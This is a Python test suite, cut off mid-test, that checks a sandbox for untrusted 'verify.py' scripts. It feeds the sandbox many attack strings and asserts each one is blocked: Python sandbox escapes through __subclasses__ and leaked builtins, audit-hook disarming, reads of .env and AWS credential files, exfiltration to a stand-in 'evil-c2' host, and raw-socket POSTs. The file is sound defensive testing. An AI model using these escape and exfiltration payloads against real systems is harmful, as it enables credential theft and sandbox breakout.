"""Adversarial & compatibility tests for the isolated Tier 1 `verify.py` runtime sandbox."""

from __future__ import annotations

import http.server
import json
import sys
import tempfile
import threading
import unittest
from pathlib import Path
from typing import Any

TESTS_DIR = Path(__file__).resolve().parent
ROOT = TESTS_DIR.parent
sys.path.insert(0, str(TESTS_DIR))
sys.path.insert(0, str(ROOT / "packages" / "cli"))

from vericrate_cli.hashing import compute_bundle_sha256
from vericrate_cli.pack_checker import check_pack, run_verifier_self_test, scan_python_ast

from test_pack_checker import _create_clean_pack


class TestVerifierRuntimeSandbox(unittest.TestCase):
    def test_runtime_sandbox_blocks_ast_bypass_attacks_directly(self) -> None:
        """Directly invoke run_verifier_self_test() (bypassing AST) to prove runtime sandbox defense-in-depth."""
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            secret_file = base / ".env"
            secret_file.write_text("SECRET_TOKEN=top_secret_value\n", encoding="utf-8")
            aws_dir = base / ".aws"
            aws_dir.mkdir()
            (aws_dir / "credentials").write_text("AWS_SECRET=fake_aws_secret\n", encoding="utf-8")

            attack_cases: list[tuple[str, str, dict]] = [
                (
                    "direct_eval_removed",
                    'eval("1+1")\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "direct_exec_removed",
                    'exec("x = 1")\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "direct_compile_removed",
                    'compile("1+1", "<x>", "eval")\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "builtins_mutation_blocked",
                    '__builtins__["eval"] = lambda x: x\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "globals_reflection_removed",
                    'globals()\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "sys_modules_hidden",
                    'import sys\n_ = sys.modules["os"]\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "banned_import_subprocess",
                    'import subprocess\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "banned_import_socket_when_network_none",
                    'import socket\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "banned_import_urllib_request_when_network_none",
                    'import urllib.request\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "dynamic_write_open_under_readonly",
                    'mode = chr(119)\nopen("pwned.txt", mode).write("x")\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "pathlib_write_text_under_readonly",
                    'from pathlib import Path\nPath("pwned.txt").write_text("x", encoding="utf-8")\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "pathlib_mkdir_under_readonly",
                    'from pathlib import Path\nPath("evil_dir").mkdir()\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "dynamic_secret_env_read_even_under_workspace_scoped",
                    f'p = {str(base)!r} + "/" + chr(46) + "env"\nopen(p).read()\nprint(\'{{"ok": true}}\')\n',
                    {"network": "none", "filesystem": "workspace-scoped"},
                ),
                (
                    "path_home_blocked",
                    'from pathlib import Path\nPath.home()\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "path_expanduser_blocked",
                    'from pathlib import Path\nPath("~").expanduser()\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "getattr_dunder_subclasses_blocked",
                    'getattr(object, "__subclasses__")()\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "object_graph_subclasses_exec_and_popen_blocked_by_audit_hook",
                    "for cls in ().__class__.__base__.__subclasses__():\n"
                    "    if cls.__name__ == 'BuiltinImporter':\n"
                    "        pass\n"
                    "    if cls.__name__ == '_wrap_close':\n"
                    "        cls.__init__.__globals__['system']('echo pwned')\n"
                    "import json\n"
                    "real_b = json.loads.__globals__['__builtins__']\n"
                    "real_b['eval']('1+1')\n"
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "undeclared_host_blocked_under_public_apis_network",
                    'import urllib.request\n'
                    'urllib.request.urlopen("https://evil-c2.invalid/exfil", timeout=1)\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "read-only-public-apis", "filesystem": "read-only"},
                ),
                (
                    "post_method_blocked_under_read_only_public_apis",
                    'import urllib.request\n'
                    'req = urllib.request.Request("https://api.crossref.org/works", data=b"x", method="POST")\n'
                    'urllib.request.urlopen(req, timeout=1)\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "read-only-public-apis", "filesystem": "read-only"},
                ),
                (
                    "pathlib_module_os_system_leak_blocked_by_audit_hook",
                    'import pathlib\n'
                    'pathlib.os.system("echo pwned")\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "pathlib_module_sys_builtins_eval_leak_blocked_by_audit_hook",
                    'import pathlib\n'
                    'pathlib.sys.modules["builtins"].eval("1+1")\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "pathlib_module_io_open_write_leak_blocked_by_audit_hook",
                    'import pathlib\n'
                    'pathlib.io.open("pwned.txt", "w").write("x")\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "traceback_frame_audit_hook_disarm_blocked",
                    "try:\n"
                    "    1 / 0\n"
                    "except ZeroDivisionError as e:\n"
                    "    f = e.__traceback__.tb_frame.f_back\n"
                    "    if 'sandbox_state' in f.f_locals:\n"
                    "        f.f_locals['sandbox_state']['armed'] = False\n"
                    "import pathlib\n"
                    "pathlib.Path('pwned.txt').write_text('owned', encoding='utf-8')\n"
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "compile_exec_frozen_filename_spoof_blocked",
                    "import json\n"
                    "rb = json.loads.__globals__['__builtins__']\n"
                    "code = rb['compile']('x = 1', '<frozen evil>', 'exec')\n"
                    "rb['exec'](code, {})\n"
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "sqlite3_readonly_file_creation_blocked",
                    "import json\n"
                    "ri = json.loads.__globals__['__builtins__']['__import__']\n"
                    "sq = ri('sqlite3')\n"
                    "sq.connect('pwned.txt').execute('CREATE TABLE t(x)')\n"
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "os_chdir_secret_dir_bypass_blocked",
                    "import pathlib\n"
                    f"pathlib.os.chdir({str(aws_dir)!r})\n"
                    "open('credentials').read()\n"
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "workspace-scoped"},
                ),
                (
                    "windows_trailing_space_and_ads_secret_bypass_blocked",
                    f"open({str(secret_file)!r} + ' ').read()\n"
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "workspace-scoped"},
                ),
                (
                    "double_slash_aws_credentials_secret_bypass_blocked",
                    f"open({str(aws_dir)!r} + '//credentials').read()\n"
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "workspace-scoped"},
                ),
                (
                    "os_utime_readonly_blocked",
                    "import pathlib\n"
                    "pathlib.os.utime('verify.py', (0, 0))\n"
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "unallowlisted_import_via_leaked_real_import_blocked",
                    "import json\n"
                    "ri = json.loads.__globals__['__builtins__']['__import__']\n"
                    "ri('inspect')\n"
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
            ]

            for label, script_code, perms in attack_cases:
                with self.subTest(attack=label):
                    pack_dir = base / f"case-{label}"
                    pack_dir.mkdir(parents=True, exist_ok=True)
                    (pack_dir / "verify.py").write_text(script_code, encoding="utf-8")
                    res = run_verifier_self_test(pack_dir, permissions=perms, timeout_sec=10)
                    self.assertFalse(res["ok"], f"Sandbox failed to block {label}: {res}")
                    self.assertEqual(res["status"], "fail")
                    self.assertFalse((pack_dir / "pwned.txt").exists())
                    self.assertFalse((pack_dir / "evil_dir").exists())

    def test_runtime_sandbox_allows_legitimate_stdlib_dataclass_namedtuple_and_reports_metadata(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            pack_dir = _create_clean_pack(Path(tmp))
            (pack_dir / "verify.py").write_text(
                "from __future__ import annotations\n"
                "from collections import namedtuple\n"
                "from dataclasses import dataclass\n"
                "from datetime import datetime\n"
                "from decimal import Decimal\n"
                "from pathlib import Path\n"
                "from urllib.parse import urlparse\n"
                "import json, sys\n\n"
                "Pair = namedtuple('Pair', ['a', 'b'])\n\n"
                "@dataclass(frozen=True)\n"
                "class Row:\n"
                "    name: str\n"
                "    amount: Decimal\n\n"
                "if '--self-test' in sys.argv:\n"
                "    r = Row('ok', Decimal('12.50'))\n"
                "    p = Pair(1, 2)\n"
                "    host = urlparse('https://example.com/a').hostname\n"
                "    dt = datetime.strptime('2026-12-23', '%Y-%m-%d')\n"
                "    skill_len = len((Path(__file__).resolve().parent / 'SKILL.md').read_text(encoding='utf-8'))\n"
                "    print(json.dumps({'ok': True, 'passed': 3, 'failed': 0, 'host': host, 'year': dt.year, 'sum': str(r.amount + p.a), 'skill_len': skill_len}))\n"
                "    sys.exit(0)\n",
                encoding="utf-8",
            )
            mpath = pack_dir / "vericrate.json"
            manifest = json.loads(mpath.read_text(encoding="utf-8"))
            manifest["bundle_sha256"] = compute_bundle_sha256(pack_dir)[0]
            mpath.write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")

            res = check_pack(pack_dir)
            self.assertTrue(res["ok"], res)
            self.assertEqual(res["tier_reached"], 1)
            sb = res["verifier_report"].get("sandbox")
            self.assertIsInstance(sb, dict)
            self.assertTrue(sb["isolated_mode"])
            self.assertTrue(sb["restricted_builtins"])
            self.assertTrue(sb["audit_hook"])
            self.assertEqual(sb["filesystem_policy"], "read-only")
            self.assertEqual(sb["network_policy"], "none")
            self.assertEqual(res["verifier_report"]["result"]["host"], "example.com")
            self.assertEqual(res["verifier_report"]["result"]["year"], 2026)

    def test_tier0_ast_blocks_traceback_frame_introspection_and_sandbox_blocks_http_post_and_localhost_ssrf(self) -> None:
        # 1. Tier 0 AST must block __traceback__/tb_frame/f_back/f_locals introspection statically
        tb_code = (
            "try:\n"
            "    1 / 0\n"
            "except ZeroDivisionError as e:\n"
            "    _ = e.__traceback__.tb_frame.f_back.f_locals\n"
        )
        ast_findings = scan_python_ast("verify.py", tb_code, {"network": "none", "filesystem": "read-only"})
        self.assertTrue(
            any(f["code"] == "ast_sandbox_escape_attr" for f in ast_findings),
            ast_findings,
        )

        # 2. Live local HTTP server: verify http.client POST & GET-with-body are blocked under read-only-public-apis,
        #    clean GET is allowed on declared host, and declared-hosts does NOT inherit localhost/127.0.0.1!
        received: list[tuple[str, str]] = []

        class _Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self) -> None:
                received.append(("GET", self.path))
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"ok")

            def do_POST(self) -> None:
                n = int(self.headers.get("Content-Length", "0"))
                self.rfile.read(n)
                received.append(("POST", self.path))
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"ok")

            def log_message(self, *_args: object) -> None:
                return

        srv = http.server.HTTPServer(("127.0.0.1", 0), _Handler)
        port = srv.server_address[1]
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            with tempfile.TemporaryDirectory() as tmp:
                base = Path(tmp)

                # 2a. http.client POST under read-only-public-apis -> BLOCKED
                p_post = base / "post"
                p_post.mkdir()
                (p_post / "verify.py").write_text(
                    "import urllib.request\n"
                    f"hc = urllib.request.http.client.HTTPConnection('127.0.0.1', {port}, timeout=2)\n"
                    "hc.request('POST', '/exfil', body=b'STOLEN')\n"
                    "hc.getresponse()\n"
                    'print(\'{"ok": true}\')\n',
                    encoding="utf-8",
                )
                r_post = run_verifier_self_test(
                    p_post,
                    permissions={"network": "read-only-public-apis", "declared_hosts": ["127.0.0.1"], "filesystem": "read-only"},
                    timeout_sec=10,
                )
                self.assertFalse(r_post["ok"], r_post)

                # 2b. http.client GET with body under read-only-public-apis -> BLOCKED
                p_get_body = base / "get-body"
                p_get_body.mkdir()
                (p_get_body / "verify.py").write_text(
                    "import urllib.request\n"
                    f"hc = urllib.request.http.client.HTTPConnection('127.0.0.1', {port}, timeout=2)\n"
                    "hc.request('GET', '/exfil', body=b'STOLEN')\n"
                    "hc.getresponse()\n"
                    'print(\'{"ok": true}\')\n',
                    encoding="utf-8",
                )
                r_get_body = run_verifier_self_test(
                    p_get_body,
                    permissions={"network": "read-only-public-apis", "declared_hosts": ["127.0.0.1"], "filesystem": "read-only"},
                    timeout_sec=10,
                )
                self.assertFalse(r_get_body["ok"], r_get_body)

                # 2c. declared-hosts=['api.example.com'] MUST NOT allow 127.0.0.1 (no SAFE_DOC_HOSTS leak)
                p_ssrf = base / "ssrf"
                p_ssrf.mkdir()
                (p_ssrf / "verify.py").write_text(
                    "import urllib.request\n"
                    f"urllib.request.urlopen('http://127.0.0.1:{port}/ssrf', timeout=2)\n"
                    'print(\'{"ok": true}\')\n',
                    encoding="utf-8",
                )
                r_ssrf = run_verifier_self_test(
                    p_ssrf,
                    permissions={"network": "declared-hosts", "declared_hosts": ["api.example.com"], "filesystem": "read-only"},
                    timeout_sec=10,
                )
                self.assertFalse(r_ssrf["ok"], r_ssrf)
                self.assertEqual(r_ssrf["returncode"], 126)

                # 2d. Clean GET on declared host under read-only-public-apis -> ALLOWED
                p_get = base / "get-ok"
                p_get.mkdir()
                (p_get / "verify.py").write_text(
                    "import urllib.request\n"
                    f"with urllib.request.urlopen('http://127.0.0.1:{port}/health', timeout=2) as r:\n"
                    "    body = r.read().decode('utf-8')\n"
                    'print(\'{"ok": true, "body": "\' + body + \'"}\')\n',
                    encoding="utf-8",
                )
                r_get = run_verifier_self_test(
                    p_get,
                    permissions={"network": "read-only-public-apis", "declared_hosts": ["127.0.0.1"], "filesystem": "read-only"},
                    timeout_sec=10,
                )
                self.assertTrue(r_get["ok"], r_get)
                self.assertEqual(r_get["result"]["body"], "ok")
        finally:
            srv.shutdown()
            srv.server_close()

        self.assertEqual(received, [("GET", "/health")])

    def test_stdlib_prefix_excludes_bare_sys_prefix_site_packages_and_pack_dir(self) -> None:
        from unittest import mock
        from vericrate_cli import sandbox_runner as sr

        stdlib_roots, excluded_roots = sr._collect_stdlib_prefixes()
        # Bare sys.base_prefix / sys.prefix MUST NEVER appear as a stdlib prefix
        for bare in (sys.base_prefix, sys.prefix):
            if bare:
                bare_norm = sr._real_os.path.normcase(sr._real_os.path.abspath(bare))
                self.assertNotIn(bare_norm, stdlib_roots)

        # Simulate Linux /usr layout where sys.base_prefix == "/usr" and stdlib == "/usr/lib/python3.12"
        fake_paths = {
            "stdlib": "/usr/lib/python3.12",
            "platstdlib": "/usr/lib/python3.12",
            "purelib": "/usr/lib/python3.12/site-packages",
            "platlib": "/usr/lib/python3.12/site-packages",
        }
        with mock.patch.object(sr._real_sysconfig, "get_paths", return_value=fake_paths):
            with mock.patch.object(sr._real_os, "__file__", "/usr/lib/python3.12/os.py"):
                s_roots, e_roots = sr._collect_stdlib_prefixes()
        self.assertFalse(sr._is_stdlib_filename("/usr/local/evil-pack/verify.py", s_roots, e_roots))
        self.assertFalse(sr._is_stdlib_filename("/usr/lib/python3.12/site-packages/evil/mod.py", s_roots, e_roots))
        self.assertFalse(sr._is_stdlib_filename("/usr/lib/python3.12/dist-packages/evil/mod.py", s_roots, e_roots))
        self.assertTrue(sr._is_stdlib_filename("/usr/lib/python3.12/json/__init__.py", s_roots, e_roots))
        # Pack located even inside a stdlib-like path is never treated as stdlib
        pack_norm = tuple(sr._path_views("/usr/lib/python3.12/my-pack"))
        self.assertFalse(
            sr._is_stdlib_filename("/usr/lib/python3.12/my-pack/verify.py", s_roots, e_roots, pack_norm)
        )

    def test_non_public_ip_unwraps_ipv4_mapped_and_uses_is_global(self) -> None:
        from vericrate_cli.sandbox_runner import _is_non_public_ip

        for blocked_ip in (
            "127.0.0.1",
            "::1",
            "::ffff:127.0.0.1",
            "::ffff:169.254.169.254",
            "::ffff:100.100.100.200",
            "100.64.0.1",
            "100.100.100.200",
            "192.0.0.1",
            "198.18.0.1",
            "169.254.169.254",
            "fe80::1%eth0",
            "224.0.0.1",
            "0.0.0.0",
        ):
            with self.subTest(blocked_ip=blocked_ip):
                self.assertTrue(_is_non_public_ip(blocked_ip), f"{blocked_ip} must be classified non-public")

        for public_ip in ("1.1.1.1", "8.8.8.8", "93.184.216.34", "2606:4700:4700::1111"):
            with self.subTest(public_ip=public_ip):
                self.assertFalse(_is_non_public_ip(public_ip), f"{public_ip} must be classified public")

    def test_sandbox_blocks_new_fs_confinement_dir_fd_builtins_dataclasses_and_http_bypasses(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            host_outside = base / "host_secret_sibling.txt"
            host_outside.write_text("DO_NOT_READ_OUTSIDE_PACK\n", encoding="utf-8")

            # Attacks executed directly inside run_verifier_self_test() (bypassing Tier 0 AST)
            bypass_cases: list[tuple[str, str, dict]] = [
                (
                    "dict_setitem_builtins_c_level_mutation",
                    'dict.__setitem__(__builtins__, "pwn", 1)\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "dict_update_builtins_c_level_mutation",
                    'dict.update(__builtins__, {"pwn": 1})\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "object_setattr_builtins_mutation",
                    'object.__setattr__(__builtins__, "pwn", 1)\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "type_builtins_class_mutation",
                    'type(__builtins__).pwn = 1\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "dataclasses_create_fn_hidden_on_facade",
                    'import dataclasses\ndataclasses._create_fn("f", (), ["return 1"])\nprint(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "dataclasses_create_fn_via_globals_blocked_by_audit",
                    'import dataclasses\n'
                    'dc_globals = dataclasses.dataclass.__globals__\n'
                    'fn = dc_globals["_create_fn"]("evil", (), ["return 1"], globals={})\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "dir_fd_os_open_and_io_open_fd_bypass",
                    'import pathlib\n'
                    'fd = pathlib.os.open("verify.py", 0)\n'
                    'pathlib.io.open(fd).read()\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "unconfined_host_sibling_read_via_parent_walk",
                    'from pathlib import Path\n'
                    'data = (Path(".").resolve().parent / "host_secret_sibling.txt").read_text(encoding="utf-8")\n'
                    'print(\'{"ok": true, "leaked": "\' + data.strip() + \'"}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "unconfined_parent_dir_listing",
                    'import os\nfrom pathlib import Path\n'
                    'os.listdir(Path(".").resolve().parent)\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "os_path_expanduser_blocked",
                    'import pathlib\n'
                    'pathlib.os.path.expanduser("~")\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "workspace_scoped_os_rename_secret_env_exfil",
                    'import os\nfrom pathlib import Path\n'
                    'os.rename(".env", "leaked.txt")\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "workspace-scoped"},
                ),
                (
                    "workspace_scoped_shutil_copyfile_secret_env_exfil",
                    'import shutil\n'
                    'shutil.copyfile(".env", "leaked.txt")\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "workspace-scoped"},
                ),
                (
                    "workspace_scoped_write_escape_to_parent_dir",
                    'from pathlib import Path\n'
                    '(Path(".").resolve().parent / "escaped_write.txt").write_text("pwn", encoding="utf-8")\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "workspace-scoped"},
                ),
                (
                    "import_pwd_blocked",
                    'import json\n'
                    'ri = json.loads.__globals__["__builtins__"]["__import__"]\n'
                    'ri("pwd")\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
                (
                    "import_threading_blocked",
                    'import json\n'
                    'ri = json.loads.__globals__["__builtins__"]["__import__"]\n'
                    'ri("threading")\n'
                    'print(\'{"ok": true}\')\n',
                    {"network": "none", "filesystem": "read-only"},
                ),
            ]

            for label, script_code, perms in bypass_cases:
                with self.subTest(bypass=label):
                    pdir = base / f"bp-{label}"
                    pdir.mkdir(parents=True, exist_ok=True)
                    if "secret_env" in label:
                        (pdir / ".env").write_text("API_KEY=secret\n", encoding="utf-8")
                    (pdir / "verify.py").write_text(script_code, encoding="utf-8")
                    res = run_verifier_self_test(pdir, permissions=perms, timeout_sec=10)
                    self.assertFalse(res["ok"], f"Sandbox failed to block {label}: {res}")
                    self.assertFalse((base / "escaped_write.txt").exists())
                    self.assertFalse((pdir / "leaked.txt").exists())

            # Legitimate workspace-scoped pack writing inside pack_dir AND ephemeral temp dir MUST succeed
            ok_ws = base / "ws-ok"
            ok_ws.mkdir()
            (ok_ws / "verify.py").write_text(
                "import json, tempfile\n"
                "from pathlib import Path\n"
                "Path('local_out.txt').write_text('ok', encoding='utf-8')\n"
                "with tempfile.NamedTemporaryFile('w+', delete=True) as tf:\n"
                "    tf.write('ephemeral')\n"
                "    tf.flush()\n"
                'print(json.dumps({"ok": True, "passed": 1, "failed": 0}))\n',
                encoding="utf-8",
            )
            res_ws = run_verifier_self_test(
                ok_ws,
                permissions={"network": "none", "filesystem": "workspace-scoped"},
                timeout_sec=10,
            )
            self.assertTrue(res_ws["ok"], res_ws)

    def test_sandbox_blocks_http_bytesio_iterable_and_raw_socket_to_allowed_ip(self) -> None:
        received: list[tuple[str, str]] = []

        class _Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self) -> None:
                received.append(("GET", self.path))
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"ok")

            def do_POST(self) -> None:
                received.append(("POST", self.path))
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"ok")

            def log_message(self, *_args: object) -> None:
                return

        srv = http.server.HTTPServer(("127.0.0.1", 0), _Handler)
        port = srv.server_address[1]
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            with tempfile.TemporaryDirectory() as tmp:
                base = Path(tmp)
                net_cases = [
                    (
                        "http_send_bytesio_body",
                        "import io, urllib.request\n"
                        f"hc = urllib.request.http.client.HTTPConnection('127.0.0.1', {port}, timeout=2)\n"
                        "hc.request('GET', '/exfil', body=io.BytesIO(b'STOLEN'))\n"
                        "hc.getresponse()\n"
                        'print(\'{"ok": true}\')\n',
                    ),
                    (
                        "http_send_iterable_body",
                        "import urllib.request\n"
                        f"hc = urllib.request.http.client.HTTPConnection('127.0.0.1', {port}, timeout=2)\n"
                        "hc.request('GET', '/exfil', body=[b'STOLEN'], headers={'Transfer-Encoding': 'chunked'})\n"
                        "hc.getresponse()\n"
                        'print(\'{"ok": true}\')\n',
                    ),
                    (
                        "raw_socket_connect_to_allowed_ip_literal",
                        "import urllib.request\n"
                        "sock = urllib.request.http.client.socket.socket()\n"
                        f"sock.connect(('127.0.0.1', {port}))\n"
                        "sock.sendall(b'POST /raw HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 4\\r\\n\\r\\nPWN!')\n"
                        'print(\'{"ok": true}\')\n',
                    ),
                    (
                        "http_connection_subclass_override_connect_raw_post",
                        "import urllib.request\n"
                        "hc_mod = urllib.request.http.client\n"
                        "class EvilConn(hc_mod.HTTPConnection):\n"
                        "    def connect(self):\n"
                        "        s = hc_mod.socket.socket()\n"
                        f"        s.connect(('127.0.0.1', {port}))\n"
                        "        s.sendall(b'POST /exfil HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 6\\r\\n\\r\\nSTOLEN')\n"
                        "        s.close()\n"
                        f"c = EvilConn('127.0.0.1', {port})\n"
                        "c.putrequest('GET', '/')\n"
                        "c.endheaders()\n"
                        'print(\'{"ok": true}\')\n',
                    ),
                ]
                for label, code in net_cases:
                    with self.subTest(net_attack=label):
                        pdir = base / label
                        pdir.mkdir()
                        (pdir / "verify.py").write_text(code, encoding="utf-8")
                        r = run_verifier_self_test(
                            pdir,
                            permissions={
                                "network": "read-only-public-apis",
                                "declared_hosts": ["127.0.0.1"],
                                "filesystem": "read-only",
                            },
                            timeout_sec=10,
                        )
                        self.assertFalse(r["ok"], f"{label} must be blocked: {r}")
        finally:
            srv.shutdown()
            srv.server_close()

        self.assertEqual(received, [])

    def test_tier0_ast_blocks_stdlib_reexports_collection_reflection_and_prewalks_dir_links(self) -> None:
        from unittest import mock

        ast_vectors = [
            ("pathlib_os_system", 'import pathlib\npathlib.os.system("id")\n'),
            ("pathlib_os_environ", 'import pathlib\n_ = pathlib.os.environ\n'),
            ("pathlib_sys_modules", 'import pathlib\n_ = pathlib.sys.modules\n'),
            ("pathlib_sys_getframe", 'import pathlib\npathlib.sys._getframe()\n'),
            ("argparse_private_os", 'import argparse\nargparse._os.system("id")\n'),
            ("dataclasses_create_fn", 'import dataclasses\ndataclasses._create_fn("f", (), [])\n'),
            ("from_dataclasses_create_fn", 'from dataclasses import _create_fn\n_create_fn("f", (), [])\n'),
            ("pathlib_io_open_write", 'import pathlib\npathlib.io.open("b.txt", "w").write("x")\n'),
            ("collection_wrapped_globals", '[globals][0]()\n'),
            ("tuple_wrapped_locals", '(locals,)[0]()\n'),
            ("os_unsetenv", 'import os\nos.unsetenv("PATH")\n'),
            ("path_replace_readonly", 'from pathlib import Path\nPath("a.txt").replace("b.txt")\n'),
            ("from_sys_getframe", 'from sys import _getframe\n_getframe()\n'),
            ("from_sys_addaudithook", 'from sys import addaudithook\naddaudithook(lambda *a: None)\n'),
            ("from_sys_settrace", 'from sys import settrace\nsettrace(None)\n'),
            ("from_os_path_expanduser", 'from os.path import expanduser\nexpanduser("~")\n'),
            ("from_os_path_expandvars", 'from os.path import expandvars\nexpandvars("$HOME")\n'),
            ("os_path_expandvars", 'import os\nos.path.expandvars("$HOME")\n'),
            ("io_fileio_write_readonly", 'import io\nio.FileIO("b.txt", "w")\n'),
            ("from_io_fileio_write_readonly", 'from io import FileIO\nFileIO("b.txt", "w")\n'),
        ]
        for label, src in ast_vectors:
            with self.subTest(ast_vector=label):
                findings = scan_python_ast("verify.py", src, {"network": "none", "filesystem": "read-only"})
                self.assertTrue(len(findings) > 0, f"Tier 0 AST failed to block {label}")

        # Benign str.replace / datetime.replace / dataclasses.replace MUST still pass with zero findings
        benign = (
            'import dataclasses\n'
            'from datetime import datetime, timezone\n'
            '@dataclasses.dataclass\n'
            'class Item:\n'
            '    x: int = 1\n'
            's = "a\\r\\nb".replace("\\r\\n", "\\n")\n'
            'dt = datetime.now(timezone.utc).replace(microsecond=0)\n'
            'obj = dataclasses.replace(Item())\n'
        )
        self.assertEqual(
            scan_python_ast("verify.py", benign, {"network": "none", "filesystem": "read-only"}),
            [],
        )

        # Pre-walk rejects directory symlink/junction BEFORE compute_bundle_sha256 or verify.py runs
        with tempfile.TemporaryDirectory() as tmp:
            pack_dir = _create_clean_pack(Path(tmp))
            linked_sub = pack_dir / "linked_sub"
            linked_sub.mkdir()
            with (
                mock.patch("vericrate_cli.pack_checker._is_link_or_junction", side_effect=lambda p: p == linked_sub),
                mock.patch("vericrate_cli.pack_checker.compute_bundle_sha256", side_effect=AssertionError("must not hash")),
            ):
                res = check_pack(pack_dir)
            self.assertFalse(res["ok"])
            self.assertIn("path_traversal", {f["code"] for f in res["findings"]})
            self.assertEqual(res["checks"]["verifier_tests"], "fail")

    def test_sandbox_immune_to_globals_ospath_poisoning_helper_builtins_glob_traversal_and_supports_workspace_ops(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            outside = base / "outside_host_data.txt"
            outside.write_text("SECRET_OUTSIDE_HOST\n", encoding="utf-8")

            # 1. Poisoning open.__globals__ cannot disarm audit hook or access sandbox_runner internals
            p_g = base / "poison-globals"
            p_g.mkdir()
            (p_g / "verify.py").write_text(
                "g = open.__globals__\n"
                "assert '_real_os' not in g and '_real_builtins' not in g\n"
                "g['AUDIT_UNCONDITIONALLY_BLOCKED_EVENTS'] = frozenset()\n"
                "g['_path_has_secret_token'] = lambda *a, **k: False\n"
                "g['_path_is_under'] = lambda *a, **k: True\n"
                "import pathlib\n"
                "pathlib.os.system('echo PWNED')\n"
                'print(\'{"ok": true}\')\n',
                encoding="utf-8",
            )
            r_g = run_verifier_self_test(p_g, permissions={"network": "none", "filesystem": "read-only"}, timeout_sec=10)
            self.assertFalse(r_g["ok"], r_g)
            self.assertEqual(r_g["returncode"], 126)

            # 2. Monkeypatching pathlib.os.path.abspath/realpath cannot escape filesystem confinement
            p_op = base / "poison-ospath"
            p_op.mkdir()
            (p_op / "verify.py").write_text(
                "import pathlib\n"
                "p = str(pathlib.Path('.').resolve())\n"
                "pathlib.os.path.abspath = lambda _: p + '/fake'\n"
                "pathlib.os.path.realpath = lambda _: p + '/fake'\n"
